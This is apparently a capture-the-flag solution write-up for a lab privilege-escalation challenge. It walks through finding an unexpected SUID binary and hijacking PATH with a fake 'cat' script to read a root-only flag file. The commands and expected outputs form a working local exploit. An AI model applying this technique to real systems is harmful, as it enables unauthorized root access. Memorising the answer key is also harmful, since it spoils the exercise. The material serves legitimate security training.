# Solution — 10-vapt / hard

**Given to you:** `problem/10-vapt/hard/` → `problem.md`, `setup.sh`

### Step 1 — Copy the provided file into the lab working area

**Command**
```bash
cd /home/azureuser/hackathon-national-cyber-drill-2026
mkdir -p lab/workspace/vapt-hard
cp problem/10-vapt/hard/setup.sh lab/workspace/vapt-hard/
```

### Step 2 — Start the lab and build the scenario (as root)

**Command**
```bash
./lab/lab.sh up
./lab/lab.sh shell
cd ~/workspace/vapt-hard
bash setup.sh
```

**Expected output**
```
setup complete. Now become the low-priv user:  su analyst
```

### Step 3 — Drop to the low-privilege user

**Command**
```bash
su analyst
cd ~
```

### Step 4 — Enumerate privesc vectors (linpeas)

**Command**
```bash
./linpeas.sh -q 2>/dev/null | grep -i logcheck
```

**Expected output**
```
/usr/local/bin/logcheck
```
linpeas flags `/usr/local/bin/logcheck` as an unexpected SUID binary. (The same
check by hand:)
```bash
find / -perm -4000 -type f 2>/dev/null | grep -v '/usr/bin/'
```

**Expected output**
```
/usr/local/bin/logcheck
```

### Step 5 — See why it's exploitable

**Command**
```bash
strings /usr/local/bin/logcheck | grep cat
```

**Expected output**
```
cat /opt/svc/status.log
```
It calls `cat` with **no absolute path**, so it is resolved via `PATH` — and it
runs as root (SUID).

### Step 6 — Hijack PATH and run it to read the root flag

**Command**
```bash
mkdir -p /tmp/x
printf '#!/bin/bash\n/bin/cat /root/root.txt\n' > /tmp/x/cat
chmod +x /tmp/x/cat
PATH=/tmp/x:$PATH /usr/local/bin/logcheck
```

**Expected output**
```
NCD2026{suid_p4th_h1j4ck_t0_r00t}
```
The SUID binary (running as root) executes **your** `cat` first, which reads the
root-only flag.

### Flag

```
NCD2026{suid_p4th_h1j4ck_t0_r00t}
```
